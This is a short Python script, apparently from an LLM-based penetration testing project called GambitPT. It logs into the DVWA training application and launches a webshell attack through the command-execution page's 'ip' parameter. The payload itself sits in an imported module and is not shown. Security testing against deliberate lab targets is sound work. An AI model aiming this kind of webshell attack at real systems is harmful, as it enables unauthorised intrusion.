# GambitPT — LLM-based Web Application Penetration Testing
# Copyright (c) 2026 Nestor Vasileiou. All rights reserved. See LICENSE.
# Non-commercial use with visible attribution; commercial use requires permission.
from run import login_dvwa, BASE_URL
from exploit.webshell import webshell

login_dvwa(BASE_URL)
webshell(
    url=f"{BASE_URL}/vulnerabilities/exec/",
    parameter="ip",
    extra_fields={"Submit": "Submit"},
)